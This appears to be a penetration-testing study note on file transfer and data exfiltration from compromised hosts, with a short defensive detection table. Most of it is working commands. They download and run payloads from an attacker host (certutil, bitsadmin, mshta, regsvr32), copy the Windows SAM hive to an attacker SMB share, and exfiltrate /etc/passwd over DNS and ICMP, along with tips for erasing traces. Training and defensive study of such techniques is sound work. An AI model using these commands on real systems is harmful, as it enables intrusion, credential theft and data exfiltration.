# File Transfer Techniques & Data Exfiltration
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ FT_HUB]]

> [!ABSTRACT] Goal
> Reliably transfer tools, payloads, and scripts to a compromised target, and exfiltrate sensitive data back to your attack machine, regardless of egress filtering, AV restrictions, or available binaries.

> [!CAUTION] Rule
> **⚠️ Always assume outbound traffic is monitored or filtered.** Start with native, low-and-slow methods (like Base64 copy-paste or SMB) before spinning up noisy HTTP servers or using heavily monitored LOLBins like `certutil`.

---

## 📋 Overview

Getting a shell is only step one; step two is getting your enumeration scripts (`winPEAS`, `LinPEAS`) and exploitation tools onto the target. The method you choose depends entirely on the target's OS, the strictness of the firewall (egress filtering), and the presence of Endpoint Detection and Response (EDR) solutions. 

---

## 📥 Phase 1: Standard File Transfers (Infiltration)

### Attack Box Setup (Hosting the Files)
```bash
# Python 3 (Most common)
python3 -m http.server 80

# Python 2 (Legacy)
python2 -m SimpleHTTPServer 80

# Python 3 (Custom/One-liner)
python3 -c "import http.server,socketserver; socketserver.TCPServer(('',80), http.server.SimpleHTTPRequestHandler).serve_forever()"

# PHP Mini Server
php -S 0.0.0.0:80

# FTP Server (Useful for older Windows targets without curl/wget)
python3 -m pyftpdlib -p 21 -w     # -w allows writable uploads
````

### To Linux Targets

```bash
# wget & curl (Standard)
wget http://172.16.5.200/file.sh -O /tmp/file.sh
curl http://172.16.5.200/file.sh -o /tmp/file.sh

# SCP (If SSH access is available)
scp /local/file forend@172.16.5.25:/tmp/file

# Base64 (When HTTP/FTP is blocked, but you have a shell)
# 1. Attacker: base64 -w0 file.elf | xclip -selection clipboard
# 2. Target: echo '<PASTED_BASE64>' | base64 -d > /tmp/file.elf && chmod +x /tmp/file.elf
```

### To Windows Targets

```powershell
# PowerShell (Standard Downloaders)
Invoke-WebRequest -Uri "http://172.16.5.200/file.exe" -OutFile "C:\Temp\file.exe"
(New-Object System.Net.WebClient).DownloadFile('http://172.16.5.200/file.exe','C:\Temp\file.exe')

# certutil (Built-in, but heavily monitored by EDR)
certutil -urlcache -split -f "http://172.16.5.200/file.exe" C:\Temp\file.exe

# Bitsadmin (Background Intelligent Transfer Service)
bitsadmin /transfer job /download /priority high http://172.16.5.200/file.exe C:\Temp\file.exe

# Base64 Decode (No external tools needed)
# Attacker: certutil -encode file.exe encoded.b64
# Target: certutil -decode C:\Temp\encoded.b64 C:\Temp\file.exe
```

---

## 🥷 Phase 2: Advanced, Stealthy & LOLBin Transfers

### Impacket SMB Server (The Windows MVP)

Why SMB?

Hosting an SMB share from your attack box is often stealthier than HTTP and bypasses web proxies. It also allows you to execute tools _without_ dropping them to disk on the target.

```bash
# Attacker: Start SMB Server
impacket-smbserver share $(pwd) -smb2support -username user -password pass

# Target: Mount and interact with the share
net use \\172.16.5.200\share /user:user pass
dir \\172.16.5.200\share\

# Target: Execute directly from the share (No disk drop!)
\\172.16.5.200\share\winPEASx64.exe

# Target: Exfiltrate files back to attacker
cmd.exe /c copy C:\Windows\System32\config\SAM \\172.16.5.200\share\SAM
```

### Netcat & OpenSSL (Raw TCP & Encrypted)

```bash
# Netcat (Raw TCP Transfer)
# Receiver (Target): nc -lvnp 4444 > received_file.exe
# Sender (Attacker): nc -nv 172.16.5.25 4444 < file_to_send.exe

# OpenSSL (Encrypted Transfer - Bypasses IDS content inspection)
# Attacker (Generate certs & host):
openssl req -newkey rsa:2048 -nodes -keyout key.pem -x509 -days 365 -out cert.pem
openssl s_server -quiet -key key.pem -cert cert.pem -port 4444 < file_to_send.exe

# Target (Receiver):
openssl s_client -quiet -connect 172.16.5.200:4444 > received_file.exe
```

### Windows FTP Scripting

```cmd
# Target: Create FTP command file and execute
echo open 172.16.5.200 21 > ftp_cmds.txt
echo user anonymous anonymous >> ftp_cmds.txt
echo binary >> ftp_cmds.txt
echo get winPEASx64.exe >> ftp_cmds.txt
echo bye >> ftp_cmds.txt
ftp -s:ftp_cmds.txt
del ftp_cmds.txt
```

### Living Off The Land (LOLBins) for Execution/Download

```powershell
# mshta (HTML Application - bypasses some AppLocker/AV)
mshta.exe http://172.16.5.200/shell.hta

# regsvr32 (Squiblydoo attack - downloads and executes COM scriptlets)
regsvr32 /s /n /u /i:http://172.16.5.200/shell.sct scrobj.dll
```

---

## 📤 Phase 3: Extreme Egress Filtering (Data Exfiltration)

When all standard ports (80, 443, 445, 21) are blocked outbound, you must tunnel data through allowed protocols.

### DNS Exfiltration (Tunneling via Subdomains)

```bash
# Attacker: Capture DNS queries
sudo tcpdump -i tun0 udp port 53 and host 172.16.5.25 -w dns_capture.pcap
# (Use tools like `dnsx` or custom scripts to decode the pcap later)

# Target: Exfiltrate /etc/passwd in 60-byte hex chunks
for chunk in $(cat /etc/passwd | xxd -p | tr -d '\n' | fold -w 60); do
  nslookup $chunk.<ATTACKER-DOMAIN>.com 2>/dev/null
done
```

### ICMP Exfiltration (Tunneling via Ping Data)

```bash
# Attacker: Capture ICMP packets
sudo tcpdump -i tun0 icmp and host 172.16.5.25 -w icmp_capture.pcap

# Target: Exfiltrate first line of /etc/passwd via ping payload
ping -c 1 -p $(cat /etc/passwd | head -1 | xxd -p | tr -d '\n') 172.16.5.200
```

---

## 🧠 Phase 4: Post-Exploitation & Cleanup

### Cleanup (Crucial for OPSEC)

Don't leave your tools behind!

- **Delete dropped files:** `rm /tmp/linpeas.sh`, `del C:\Temp\winPEAS.exe`.
- **Clear execution history:** If you used PowerShell to download, clear the `ConsoleHost_history.txt`.
- **Dismount SMB shares:** `net use * /delete /y` on Windows to remove mapped attacker drives.
- **Kill background jobs:** If you used `bitsadmin`, clear the queue: `bitsadmin /reset /allusers`.

---

## 🗺️ Exam Mental Model

```text
File Transfer Decision Tree
 ├── 1. Is HTTP/HTTPS (80/443) allowed outbound?
 │    ├── YES (Linux) ➔ wget / curl
 │    ├── YES (Windows) ➔ Invoke-WebRequest / certutil / bitsadmin
 │    └── NO ➔ Go to Step 2
 ├── 2. Is SMB (445) allowed outbound to attacker?
 │    └── YES ➔ Impacket SMB Server (Best for Windows, no disk drop)
 ├── 3. Is SSH (22) available?
 │    └── YES ➔ SCP / SFTP
 ├── 4. Are ALL ports blocked (Strict Egress)?
 │    ├── Small file ➔ Base64 encode ➔ Copy/Paste via terminal
 │    ├── Large file ➔ DNS Exfiltration / ICMP Tunneling
 │    └── Interactive ➔ Netcat / OpenSSL raw TCP on allowed port
 └── 5. EDR/AV blocking standard downloaders?
      └── Use LOLBins (mshta, regsvr32) or execute directly from SMB share
```

---

## 🛡️ Defensive Perspective

|Attack Vector|Detection (EDR/Logs)|Mitigation|
|---|---|---|
|**certutil / bitsadmin**|Event ID 4688 (Process creation with `urlcache` or `/transfer`), Sysmon Event ID 1.|Block `certutil.exe` from making network connections via AppLocker/WDAC. Monitor BITS transfer logs.|
|**Impacket SMB**|Unexpected outbound SMB (445) connections to external IPs, SMB authentication logs from unknown sources.|Block outbound SMB (445) at the perimeter firewall. Require SMB signing.|
|**DNS/ICMP Tunneling**|Abnormally large DNS TXT queries, high volume of ICMP echo requests with large payloads, high entropy in DNS subdomains.|Implement DNS query size limits, restrict outbound DNS to approved internal resolvers only, monitor ICMP payload sizes.|
|**LOLBins (mshta/regsvr32)**|`mshta.exe` or `regsvr32.exe` making outbound network connections or spawning `cmd.exe`/`powershell.exe`.|Use EDR to flag suspicious process trees. Restrict LOLBIN execution via AppLocker/WDAC.|

---

## 📚 Key Takeaways

Must Remember

1. **Impacket SMB is King:** For Windows targets, hosting an SMB share is superior to HTTP. It allows you to run tools like `winPEAS` or `mimikatz` _directly from the share_ without ever writing them to the target's disk, heavily reducing your AV/EDR footprint.
2. **Base64 is the Ultimate Fallback:** If the target has absolutely no outbound internet access and you can't set up a reverse tunnel, just Base64 encode your script on your attack box, copy it to your clipboard, and paste it into the target's terminal.
3. **Beware of `certutil`:** While `certutil -urlcache` is a classic CTF trick, modern EDRs instantly flag it when it makes outbound network connections. Prefer `Invoke-WebRequest` or SMB shares in modern environments.
4. **Clean up your BITS jobs:** If you use `bitsadmin` to download a file and the transfer fails or you abort it, the job stays in the queue. Run `bitsadmin /reset` to clean up, otherwise it will keep trying to beacon out and alert the SOC.

---

## 🔗 Related Topics

- [Shells, Payloads & Buffer Overflow](app://obsidian.md/Shells,%20Payloads%20&%20Buffer%20Overflow)
- [Pivoting and Tunneling](app://obsidian.md/Pivoting%20and%20Tunneling)
- [Active Directory Enumeration](app://obsidian.md/Active%20Directory%20Enumeration)
- [Living Off The Land (LOLBins)](app://obsidian.md/Living%20Off%20The%20Land%20\(LOLBins\))

---

## 🧪 Practice

- [ ] Set up an Impacket SMB server and execute `winPEASx64.exe` on a Windows target _without_ copying the file to the target's C: drive.
- [ ] Base64 encode a small bash script, copy it to your clipboard, and paste/decode it on a Linux target that has no outbound internet access.
- [ ] Transfer a file using OpenSSL encrypted sockets (`s_server` / `s_client`) to bypass an IDS that inspects raw TCP payloads.
- [ ] Write a Windows `.bat` script that uses the native `ftp.exe` client to automatically log in and download a payload from your `pyftpdlib` server.
- [ ] Exfiltrate the contents of `/etc/passwd` using a bash loop that encodes the file into hex and sends it out via DNS `nslookup` queries.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ FT_HUB]]  ·  Manual home → [[README]]

